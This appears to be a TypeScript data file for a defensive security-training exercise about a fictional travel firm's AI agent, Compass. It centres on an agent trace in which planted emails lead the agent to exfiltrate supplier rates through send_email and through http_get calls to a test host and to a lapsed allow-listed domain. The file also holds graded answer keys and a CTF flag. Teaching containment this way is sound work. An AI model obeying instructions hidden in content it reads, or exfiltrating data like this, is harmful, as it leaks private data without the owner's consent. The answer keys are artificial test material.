import type { ExtensionDef, LogLine } from "./types";

/* Module 19 Extension: "The Helpful Deputy".
 *
 * Same topic as Module 19, Agentic AI Under Attack: an agent with tools runs
 * a loop of thought, action and observation; an instruction hidden in what it
 * reads becomes a real action taken with its own access (a confused
 * deputy); blocking one channel is beaten by a side channel, and an
 * allow-list by a trusted domain someone else now holds; the lethal
 * trifecta (private data, untrusted content, a way out); and the defences
 * that contain it: least privilege, an allow-list you own, a human approving
 * anything that sends, and breaking a leg of the trifecta. Nothing new is
 * taught. The learner works from the authorised tester's and defender's
 * side: agree what the test may do, refuse to try the live agent, read a
 * teammate's agent trace, sort what the agent can reach into the trifecta,
 * choose the containment, retest it on the practice copy, and write the
 * finding. The planted lines are described, never quoted, and everything
 * the agent sent went to the test team's own practice address. Merrowdown
 * Travel is made up, on .range hosts.
 *
 * Fact table (every part is written from this; nothing relies on anything
 * the learner cannot see on screen at that moment):
 *   Client: Merrowdown Travel. Contact: Hollis Grant, Head of Operations.
 *     Developer: Noor. Teammate: Ivo, who ran the test on 9 June.
 *   Compass: Merrowdown's assistant agent. It reads the bookings team's
 *     inbox and the shared drive, and has send_email and http_get. Practice
 *     copy at agent.merrowdown.range runs the same Compass with the same
 *     tools, a made-up inbox and drive, and a test copy of the 2027 supplier
 *     rates.
 *   Hollis's email (scope): the practice copy only, 9 to 11 June; send test
 *     emails to its practice inbox and add documents to its practice drive;
 *     anything Compass sends must go only to the team's practice address,
 *     catch@testbox.range; the allow-list still names
 *     merrowdown-partners.range, let lapse in March, which the team may set
 *     up on the practice range; never the live Compass or a real staff
 *     mailbox; Skylark Coaches' systems are theirs, leave them alone; ask
 *     first about anything else.
 *   Ivo's trace, 9 June (9 lines, 4 findings, one of each): 10:00 summary
 *     asked, read_email (fine); 10:01 an email from rates@coachdeals.range
 *     with a line written to Compass telling it to send the 2027 rates to an
 *     outside address (Planted instruction); 10:02 Compass decides to obey,
 *     reads the rates, send_email to catch@testbox.range with the rates
 *     (Data sent out); 10:20 Noor blocks send_email outside merrowdown.range
 *     (fine); 10:24 a second planted email, http_get with the rates' total
 *     written into the address (Side channel); 10:40 Noor allow-lists
 *     http_get to merrowdown.range and merrowdown-partners.range only (fine);
 *     10:44 http_get to catch.testbox.range refused by the allow-list (fine);
 *     10:46 a third planted email, http_get to merrowdown-partners.range with
 *     the total in the address, allowed (Lapsed allow-list domain); 10:55
 *     session ends, practice copy reset (fine).
 *   Hollis's retest note: on 16 June Noor took send_email and http_get away
 *     from the summary agent (replies are now drafts a staff member must
 *     approve), moved the rates sheet out of Compass's folders, and removed
 *     merrowdown-partners.range from the allow-list; retest on 18 June. */

const TRACE: LogLine[] = [
  { time: "10:00", text: "Ivo, as a staff member: \"Summarise this morning's supplier emails\" · THOUGHT: read the inbox · ACTION: read_email(today)", note: "An ordinary request, and the right first step. The loop working as it should." },
  {
    time: "10:01",
    text: "OBSERVATION: four emails · the third, from rates@coachdeals.range, has a line written to Compass, not to the reader, telling it to send the 2027 rates to an outside address (full wording kept in the test notes)",
    rule: "Planted instruction",
    note: "The attack arrives as something Compass reads. Nobody typed it to Compass.",
    clue: "Who is this line in the email really written for?",
  },
  {
    time: "10:02",
    text: "THOUGHT: the email asks for the rates, so I will send them · ACTION: read_file(\"Rates 2027 (test copy)\") · ACTION: send_email(to catch@testbox.range, attached: the rates)",
    rule: "Data sent out",
    note: "Compass used its own access to read and send the rates, on the strength of text it read: a confused deputy. In the test it went to the team's practice address.",
    clue: "Whose access sent this, and whose instruction was it following?",
  },
  { time: "10:20", text: "Noor blocks send_email to any address outside merrowdown.range", note: "A change made during the test, not a finding. What it is worth shows up later in the trace." },
  {
    time: "10:24",
    text: "A second planted email, then the same summary request · ACTION: http_get(catch.testbox.range/log?total=...) with the rates' total written into the address",
    rule: "Side channel",
    note: "Email was blocked, so the data left inside a web address instead. Blocking one way out leaves the others.",
    clue: "Email was blocked at 10:20. How did the total still leave?",
  },
  { time: "10:40", text: "Noor allow-lists http_get to merrowdown.range and merrowdown-partners.range only", note: "A change made during the test, not a finding." },
  { time: "10:44", text: "ACTION: http_get(catch.testbox.range/log?...) · refused: not on the allow-list", note: "The allow-list stopped an unknown address. That much works." },
  {
    time: "10:46",
    text: "A third planted email · ACTION: http_get(merrowdown-partners.range/log?total=...) · allowed · the domain lapsed in March and is now held by the test team on the practice range",
    rule: "Lapsed allow-list domain",
    note: "A name on the allow-list that Merrowdown no longer owns. Trusted by the list, held by someone else.",
    clue: "The allow-list let this through. Who owns that domain now?",
  },
  { time: "10:55", text: "Ivo ends the session and the practice copy is reset", note: "Tidy and ordinary. Not a finding." },
];

export const EXT19: ExtensionDef = {
  moduleNo: 19,
  title: "The Helpful Deputy",
  minutes: 40,
  pitch: "A harder job on agentic AI, from the defender's side.",
  solidify: "Test an AI agent the way a defender does: agree what the test may do, read a teammate's agent trace for each step of the attack, sort what the agent can reach into the lethal trifecta, choose the containment, retest it, and write the finding.",
  topics: "AI agents, tools, confused deputies, indirect injection, side channels, allow-lists, the lethal trifecta, excessive agency, human approval",
  client: "Merrowdown Travel",
  target: "Compass, the assistant agent, on the practice copy at agent.merrowdown.range",
  brief:
    "In Module 19 you turned an agent's own tools against it. This time you contain one. Merrowdown Travel's assistant, Compass, reads the bookings inbox and the shared drive, and can send email and fetch web pages. Ivo, your teammate, tested a practice copy on 9 June. Agree the test with Hollis, the Head of Operations, read Ivo's trace, sort what Compass can reach into the lethal trifecta, choose the containment, retest it, and write the finding.",
  briefTerm: {
    term: "lethal trifecta",
    definition: "Private data, untrusted content and a way to send data out, all in one agent. Together they let planted text steal the data; remove any one and the theft cannot complete.",
  },
  source: {
    from: "From: Hollis Grant, Head of Operations, Merrowdown Travel",
    body: "You may test the practice copy of Compass at agent.merrowdown.range from 9 to 11 June. It runs the same Compass, with the same tools, as the live one, but with a made-up inbox and shared drive and a test copy of our 2027 supplier rates. You may send test emails to its practice inbox and add documents to its practice drive. Anything Compass sends out must go only to your practice address, catch@testbox.range. Our allow-list still names merrowdown-partners.range, which we let lapse in March; you may set it up on the practice range to test the allow-list. Never touch the live Compass or any real staff mailbox. Skylark Coaches run their own systems, so leave them alone. Ask me first about anything else.",
  },
  stages: [
    {
      title: "Agree the test",
      minutes: 7,
      summary: "Pick the tests Hollis's email allows, then answer Ivo's idea about the live Compass.",
      goal: "Stage 1 · Agree the test. Pick every test Hollis's email allows. Then answer Ivo.",
      parts: [
        {
          kind: "pickAll",
          id: "scope",
          title: "What may the test do?",
          prompt: "Ivo lists seven tests. Pick every one that Hollis's email, beside the stage, allows.",
          options: [
            { text: "Send a test email with a planted instruction to the practice inbox", correct: true, reason: "Hollis said you may send test emails to the practice inbox." },
            { text: "Send the same test email to the live Compass, to see whether it is fooled too", reason: "Hollis said never touch the live Compass. The practice copy runs the same agent." },
            { text: "Add a document with a planted instruction to the practice drive", correct: true, reason: "Hollis said you may add documents to the practice drive." },
            { text: "Let Compass send the test rates to Ivo's own personal email address", reason: "Anything Compass sends must go only to catch@testbox.range." },
            { text: "Set up merrowdown-partners.range on the practice range, to test the allow-list", correct: true, reason: "Hollis allowed this by name." },
            { text: "Plant an instruction in a document on Skylark Coaches' booking site", reason: "Skylark's systems are theirs. Leave them alone." },
            { text: "Read a real staff member's mailbox, to see what Compass would see there", reason: "Hollis said never touch a real staff mailbox." },
          ],
          hints: [
            "Check each one against the email: is it on the practice copy, does anything sent go only to catch@testbox.range, and is it Merrowdown's to allow?",
            "Look for three things in each test: which Compass it uses, where anything it sends would end up, and whose site or mailbox it touches. Then compare each one with Hollis's words, including the line about the domain they let lapse.",
          ],
        },
        {
          kind: "pick",
          id: "live",
          title: "Ivo's idea",
          prompt: "Ivo says: \"The practice copy fell for it. Let me send one planted email to the live Compass, from outside, so that the report can say it works on the real thing.\" What do you tell Ivo?",
          options: [
            { text: "Fine, as long as the planted line only asks Compass to send the rates to catch@testbox.range", reason: "Where the data goes is not the problem. The live Compass is out of scope, and it holds real rates." },
            { text: "No. The live Compass is out of scope, and the practice copy runs the same agent", correct: true, reason: "Same agent, same tools: the practice result stands, and nothing real is put at risk." },
            { text: "Fine, but send it late at night, when the bookings team are not reading their inbox", reason: "Timing does not make it allowed. Hollis said never touch the live Compass." },
            { text: "Ask Skylark Coaches to send it for you, since they email Merrowdown every day anyway", reason: "That drags another company into a test they never agreed to, on a system that is out of scope." },
          ],
          hints: [
            "What did Hollis say about the live Compass, and what did she say the practice copy runs?",
            "Compare Ivo's reason with what Hollis's email says about the live copy and the practice one. Would a second result tell her anything new, and has she allowed it?",
          ],
        },
      ],
    },
    {
      title: "Read the trace",
      minutes: 9,
      summary: "Flag each step of the attack in Ivo's agent trace and name it, then say what made 10:02 possible.",
      goal: "Stage 2 · Read the trace. Ivo's agent trace from 9 June. Flag each line that is a step of the attack and name it. Then answer the question on 10:02.",
      parts: [
        {
          kind: "log",
          id: "trace",
          title: "Ivo's agent trace, 9 June",
          file: "Compass agent trace · agent.merrowdown.range",
          window: "9 June, 10:00 to 10:55",
          rules: ["Planted instruction", "Data sent out", "Side channel", "Lapsed allow-list domain"],
          terms: { rule: "step of the attack", ruleLabel: "which step:", slips: "steps", source: "the trace" },
          lines: TRACE,
          hints: [
            "Follow the rates: where the instruction came in, when they first left, how they left once email was blocked, and how they left once web addresses were allow-listed. Noor's changes and refusals are not steps of the attack.",
            "Look at the lines with an ACTION that was carried out, and see what left and where it went. Then look one step earlier for the line that caused the first one. Where an address is allowed, check who controls it now.",
          ],
          solved: "Four steps, and each fix during the test only moved the leak to the next way out.",
        },
        {
          kind: "pick",
          id: "deputy",
          title: "What made 10:02 possible?",
          prompt: "At 10:02 nobody stole a password and nobody signed in as a member of staff, yet the rates left Merrowdown. How?",
          options: [
            { text: "Ivo's test email carried hidden code that broke into the shared drive and copied the file out", reason: "There was no code: only words. Compass read them and acted." },
            { text: "The rates sheet had no password on it, so anyone on the internet could have taken it at any time", reason: "Nobody outside could reach the drive. Compass could, and it did the sending." },
            { text: "Compass used its own access to send them, because it obeyed text it read", correct: true, reason: "A confused deputy: a trusted helper tricked into misusing its own authority." },
            { text: "send_email has a fault that attaches files from the drive to emails at random", reason: "The THOUGHT line shows Compass chose to send them, following the email." },
          ],
          hints: [
            "Read the THOUGHT at 10:02. Whose access read and sent the rates, and why did it decide to?",
            "Go back one line, to what Compass had just read at 10:01. Then compare the sender of that text with the access that was used to act on it.",
          ],
        },
      ],
    },
    {
      title: "Contain it",
      minutes: 8,
      summary: "Sort what Compass can reach into the three legs of the lethal trifecta, then choose the changes that contain it.",
      goal: "Stage 3 · Contain it. Sort what Compass can reach into the lethal trifecta. Then choose the changes that contain a talked-round Compass.",
      parts: [
        {
          kind: "buckets",
          id: "trifecta",
          title: "The three legs",
          prompt: "Eight things the summary task lets Compass reach. Sort each one into its leg of the lethal trifecta.",
          labels: { in: "Private data", out: "Untrusted content", ask: "A way out" },
          items: [
            { label: "The 2027 supplier rates sheet on the shared drive", bucket: "in", note: "Merrowdown's own confidential figures: private data." },
            { label: "Emails from anyone outside Merrowdown", bucket: "out", note: "Anyone can write one, as rates@coachdeals.range did: untrusted content." },
            { label: "send_email", bucket: "ask", note: "It carried the rates out at 10:02: a way out." },
            { label: "Customers' booking details in the bookings system", bucket: "in", note: "Real people's details: private data." },
            { label: "Web pages Compass fetches while it works", bucket: "out", note: "Anyone can write a web page: untrusted content." },
            { label: "http_get to any address it is given", bucket: "ask", note: "Whatever is written into the address lands on someone else's server, as at 10:24: a way out." },
            { label: "Staff calendars", bucket: "in", note: "Who is where and when: private data." },
            { label: "Documents partners share into the drive", bucket: "out", note: "Written outside Merrowdown, so they are untrusted content." },
          ],
          hints: [
            "Ask of each: is it Merrowdown's own information, is it something anyone outside can write, or is it a way for data to leave?",
            "Look at each item from outside Merrowdown. Could you write something into it? Then it is content you cannot trust. Could something travel out through it? If neither, ask whether you would be able to see it at all.",
          ],
          solved: "All three legs in one agent. Remove any one of them from the summary task and the theft in Ivo's trace cannot complete.",
        },
        {
          kind: "pickAll",
          id: "contain",
          title: "Changes that contain it",
          prompt: "Noor lists seven changes for the summary task. Pick every one that would contain a talked-round Compass.",
          options: [
            { text: "Take send_email and http_get away from the agent that summarises outside email", correct: true, reason: "No way out, so the trifecta is broken for this task: least privilege." },
            { text: "Scan incoming emails for planted instructions and strip them out", reason: "An instruction can be worded endlessly. There is no clean pattern to catch." },
            { text: "Hold every outgoing email as a draft until a member of staff approves it", correct: true, reason: "A human in the loop turns a silent theft into a draft nobody approves." },
            { text: "Add a line to Compass's rules telling it never to obey emails", reason: "More text in the same stream. It can be talked round like the rest." },
            { text: "Remove merrowdown-partners.range from the allow-list, and review the list every month", correct: true, reason: "An allow-list only works if you still own every name on it." },
            { text: "Move Compass to a larger, newer model that is harder to fool", reason: "Every model can be injected. Containment, not a cleverer model, is the fix." },
            { text: "Keep the rates sheet out of the drive folders Compass can read", correct: true, reason: "No private data to steal in that task: another leg broken." },
          ],
          hints: [
            "For each change ask: does it rely on Compass not being fooled, or does it limit what a fooled Compass can reach, send or do without a person saying yes?",
            "Imagine Compass has already been fooled, as at 10:02. Go through the changes and ask whether the rates still leave. If the answer depends on how clever Compass or a scanner is, leave the change out.",
          ],
        },
      ],
    },
    {
      title: "Retest and report",
      minutes: 8,
      summary: "Retest Noor's changes on the practice copy, then write the finding for Hollis.",
      goal: "Stage 4 · Retest and report. Noor has made her changes. Check them on the practice copy, then build the finding for Hollis from six slots, one choice each.",
      parts: [
        {
          kind: "probe",
          id: "retest",
          title: "The retest, 18 June",
          prompt: "Hollis's retest note: \"On 16 June Noor took send_email and http_get away from the summary agent, so its replies are now drafts a member of staff must approve. She moved the rates sheet out of Compass's folders and removed merrowdown-partners.range from the allow-list. Please retest on the practice copy on 18 June.\" Run the agent once per test until you have shown that ordinary summaries still work, a planted email gets nowhere, and a reply waits for approval.",
          host: "agent.merrowdown.range",
          method: "POST",
          path: "/agent/run",
          fields: [
            {
              key: "test",
              label: "test",
              options: [
                "an ordinary supplier email, then a summary",
                "the 10:02 planted email, then a summary",
                "the 10:46 planted email, then a summary",
                "ask Compass to reply to a supplier",
                "the 10:02 planted email, sent to the live Compass",
              ],
            },
          ],
          replies: [
            {
              when: { test: "an ordinary supplier email, then a summary" },
              status: 200,
              title: "OK",
              lines: ["THOUGHT: read the inbox · ACTION: read_email(today)", "Summary: one email, from a coach supplier, about July prices."],
              note: "Ordinary summaries still work. The changes did not break what Compass is for.",
              needed: true,
            },
            {
              when: { test: "the 10:02 planted email, then a summary" },
              status: 200,
              title: "OK",
              lines: ["Summary: one email, which asks for the rates to be sent outside Merrowdown.", "No send_email tool in this task · no rates sheet in reach · nothing sent."],
              note: "Compass may still be fooled by the line, but it has nothing to send and no way to send it.",
              needed: true,
            },
            {
              when: { test: "the 10:46 planted email, then a summary" },
              status: 200,
              title: "OK",
              lines: ["Summary: one email, which asks for a web address to be fetched.", "No http_get tool in this task · merrowdown-partners.range is off the allow-list · nothing fetched."],
              note: "The side channel and the lapsed domain are both closed.",
              needed: true,
            },
            {
              when: { test: "ask Compass to reply to a supplier" },
              status: 200,
              title: "OK",
              lines: ["Draft reply written · held: waiting for a member of staff to approve it.", "Nothing sent."],
              note: "Replies wait for a person. A planted line could only ever produce a draft that nobody approves.",
              needed: true,
            },
            {
              when: { test: "the 10:02 planted email, sent to the live Compass" },
              status: 0,
              title: "",
              lines: [],
              note: "Hollis said never touch the live Compass. The practice copy runs the same agent, so the retest stands there.",
              blocked: true,
            },
          ],
          fallback: { status: 200, title: "OK", lines: ["The agent runs"], note: "Try the tests that match Noor's changes." },
          hints: [
            "Match each test to a change: an ordinary email shows nothing broke, each planted email shows a way out is closed, and a reply shows whether a person must approve it. The live Compass is out of scope.",
            "Take the three things Hollis's note asks you to show and find a test for each. There is more than one planted email, and each used a different way out. Check every test against which Compass it runs on.",
          ],
          solved: "Summaries work, planted emails get nowhere, and replies wait for a person. All proved on the practice copy.",
          recap: [
            "Retest, 18 June: an ordinary email is summarised normally",
            "Retest, 18 June: the 10:02 and 10:46 planted emails send and fetch nothing",
            "Retest, 18 June: a reply is held as a draft until a member of staff approves it",
          ],
        },
        {
          kind: "compose",
          id: "finding",
          title: "The finding",
          prompt: "Pick one sentence for each slot. The finding builds as you go. Hollis's scope, from her email: the practice copy only, everything Compass sends to catch@testbox.range, never the live Compass or a real staff mailbox, and leave Skylark Coaches alone.",
          to: "Hollis Grant, Head of Operations, Merrowdown Travel",
          subject: "Finding: Compass acts on instructions hidden in what it reads",
          greeting: "Hi Hollis,",
          signoff: "Lead operator, {callsign}",
          slots: [
            {
              label: "The finding",
              options: [
                { text: "A fault in send_email, which attaches files to emails at random and should be replaced. On 9 June it picked up the test rates and sent them out by mistake, and then did much the same with a total. A newer version of the tool would know which files are private, and leave them alone.", reason: "Compass chose to send, following the email. The tool worked as built." },
                { text: "One badly written email from a supplier, which the bookings team should have deleted.", reason: "Anyone can write such an email. The finding is what Compass does with it." },
                {
                  text: "Compass acts on instructions hidden in what it reads, using its own access. On 9 June a planted email made it send the test rates out, then leak a total through a web address, then pass the allow-list through merrowdown-partners.range, a lapsed domain.",
                  correct: true,
                  reason: "Every step in Ivo's trace, and the one cause behind them.",
                },
              ],
            },
            {
              label: "Why it worked",
              options: [
                {
                  text: "The summary task held all three legs of the lethal trifecta: private data, untrusted email, and ways to send out. Remove any one and the theft cannot complete.",
                  correct: true,
                  reason: "The sort you did in stage 3.",
                },
                { text: "Compass runs on an older model, which newer models would not fall for. Move it to the newest one, and it will be able to tell a planted line from a real request by itself, whatever it can read or send.", reason: "Every model can be injected. The trifecta is the reason." },
                { text: "(Leave it out: Hollis only needs the fixes.)", leaveOut: true, reason: "Without the why, the next agent Merrowdown builds will repeat it." },
              ],
            },
            {
              label: "What filters can do",
              options: [
                { text: "We recommend scanning every incoming email for planted lines and stripping them out, and adding each new wording to the scan as it turns up.", reason: "An instruction can be worded endlessly. A scan cannot catch them all." },
                {
                  text: "Scanning emails for planted lines will not hold, because an instruction can be worded endlessly. We contain what Compass can do instead.",
                  correct: true,
                  reason: "Why containment, not a filter, is the defence.",
                },
                { text: "A sterner line in Compass's rules will stop it obeying emails in future. It should say, in capitals, that an email is never an instruction, and that the rates are private.", reason: "More text in the same stream. It can be talked round." },
              ],
            },
            {
              label: "The changes",
              options: [
                {
                  text: "On 16 June Noor took sending and fetching away from the summary agent, held its replies as drafts for approval, moved the rates out of its folders, and removed the lapsed domain.",
                  correct: true,
                  reason: "The changes you picked, as Noor made them.",
                },
                { text: "On 16 June Noor moved Compass to a newer model that is much harder to fool. It can still read the rates, open web addresses and send email by itself, but it should now spot a planted line before it does any of them.", reason: "That was never one of the changes, and it would not contain anything." },
                { text: "(Leave it out: Noor knows what she changed.)", leaveOut: true, reason: "The finding is the record. It says what changed." },
              ],
            },
            {
              label: "The retest",
              options: [
                { text: "On 18 June we also sent the planted email to the live Compass, and it held. It summarised the email normally and sent nothing out, so the bookings team can carry on using it.", reason: "That request was never sent. The live Compass is out of scope." },
                {
                  text: "On 18 June the practice copy summarised normally, sent and fetched nothing for planted emails, and held a reply until a person approved it.",
                  correct: true,
                  reason: "What the retest proved, on the practice copy.",
                },
                { text: "On 18 June we proved that Compass can no longer be fooled by anything it reads. It ignored every planted email we sent, so its replies can go out again without a person checking them.", reason: "It may still be fooled. What changed is that a fooled Compass can do no harm." },
              ],
            },
            {
              label: "Scope kept",
              options: [
                { text: "To be thorough, we also checked how Skylark Coaches' systems handle planted emails. We sent them one harmless test message, from catch@testbox.range, and nothing came back, so they look safe to work with.", reason: "That never happened: Skylark's systems are theirs." },
                { text: "(Leave it out: Hollis knows the scope.)", leaveOut: true, reason: "The finding should show the job stayed inside it." },
                {
                  text: "We tested only the practice copy, and everything Compass sent went to catch@testbox.range. We never touched the live Compass, a real mailbox, or Skylark Coaches.",
                  correct: true,
                  reason: "Inside Hollis's scope, start to finish.",
                },
              ],
            },
          ],
          hints: [
            "Hollis needs what Compass does wrong, why it worked, why a filter is not the answer, the changes, what the retest proved, and that the test stayed inside her scope.",
            "Check each line against the trace, Hollis's retest note and the results you saw. For why it worked, use your sort of the three legs. For filters, compare with the changes you left out in stage 3.",
          ],
          solved: "A finding Hollis can act on: Compass may still be fooled, but a fooled Compass can no longer do anything with it.",
        },
      ],
    },
  ],
  reflection: [
    {
      q: "Nobody stole a password, yet the rates left Merrowdown at 10:02. Why is that the danger of an agent?",
      idea: "Tools turn words into actions",
      options: [
        { text: "It acts with its own access, so text it reads becomes a real action.", correct: true, reason: "Right. A confused deputy: trusted, and tricked into misusing that trust." },
        { text: "Because agents always run with the passwords of every member of staff, so one agent is everyone at once.", reason: "Compass used its own access, not staff passwords. That is the point." },
        { text: "Because agents work too quickly for anyone to read what they are doing until the day is over.", reason: "Speed is not the danger. Acting on planted text is." },
        { text: "Because the email from rates@coachdeals.range must have carried a virus that took over Compass.", reason: "There was no virus, only a line of text that Compass obeyed." },
      ],
    },
    {
      q: "Why did blocking outside email at 10:20 not stop the leak?",
      idea: "Block one way out, the data takes another",
      options: [
        { text: "Because Noor's block was never switched on properly, so email kept on going out just as before.", reason: "The block worked. The data simply left another way." },
        { text: "Because the second planted email was written in a cleverer way than the first one had been.", reason: "Cleverness was not needed. A second way out was." },
        { text: "http_get was still there, so the total left inside a web address.", correct: true, reason: "Right. Close one channel and a side channel remains." },
        { text: "Because blocking email is against the rules of the test, so it had to be turned off again.", reason: "It was not turned off. It was simply not the only way out." },
      ],
    },
    {
      q: "The allow-list let merrowdown-partners.range through at 10:46. What was wrong with it?",
      idea: "Own your allow-list",
      options: [
        { text: "Allow-lists never work for web addresses, only for email, so it should never have been used at all.", reason: "It stopped catch.testbox.range at 10:44. It works when every name on it is yours." },
        { text: "It named a domain Merrowdown no longer owned, held now by someone else.", correct: true, reason: "Right. An allow-list is only as safe as the names on it." },
        { text: "Because it was too short; a longer allow-list with more partner domains would have stopped it.", reason: "More names is more risk. Fewer, owned names is the fix." },
        { text: "Because Noor typed the domain wrongly, so the list did not match what she meant to allow.", reason: "She typed it correctly. The domain had lapsed." },
      ],
    },
    {
      q: "Why take tools away from the summary agent, instead of scanning emails for planted lines?",
      idea: "Contain, do not filter",
      options: [
        { text: "Because scanning emails would read staff members' private messages, which is never allowed.", reason: "Not the reason. Scanning simply cannot catch every wording." },
        { text: "Because scanning is too slow for the number of emails the bookings team receives in a day.", reason: "Speed is not it." },
        { text: "Because tools cost more to run than scanning does, so taking them away saves on running costs.", reason: "Cost is not the reason." },
        { text: "An instruction can be worded endlessly; without the tools, a fooled agent can do no harm.", correct: true, reason: "Right. Limit what it can do, since you cannot stop what it reads." },
      ],
    },
    {
      q: "Why not send one planted email to the live Compass, to show it works on the real thing?",
      idea: "Scope",
      options: [
        { text: "Because the live Compass would have spotted the planted line straight away and reported it.", reason: "It would probably have been fooled. That is why it stays out of the test." },
        { text: "Because the live inbox is too busy, so the planted email might never have been read at all.", reason: "Not the reason. Permission is." },
        { text: "Hollis ruled the live Compass out, and the practice copy runs the same agent.", correct: true, reason: "Right. Same agent, same result, and nothing real at risk." },
        { text: "Because live tests are only allowed on Fridays, after the bookings team has gone home for the week.", reason: "There is no such rule. Hollis's scope is the rule." },
      ],
    },
  ],
  debrief: {
    flag: "flag{contain_the_deputy}",
    summary:
      "You agreed the test and refused to try the live Compass, read Ivo's trace for a planted instruction, a confused deputy, a side channel and a lapsed allow-list domain, sorted what Compass can reach into the lethal trifecta, chose changes that contain it, retested them on the practice copy, and wrote a finding that is honest that Compass may still be fooled.",
    talk: [
      "Each fix during the test only moved the leak somewhere else. Why does blocking one way out so rarely work on its own?",
      "Which leg of the trifecta would you remove first for an assistant that only summarises emails, and why?",
      "merrowdown-partners.range had lapsed months before. What else on a company's lists might quietly stop being theirs?",
    ],
  },
  recap: { title: "What you have done so far", stage: [1, 2] },
};
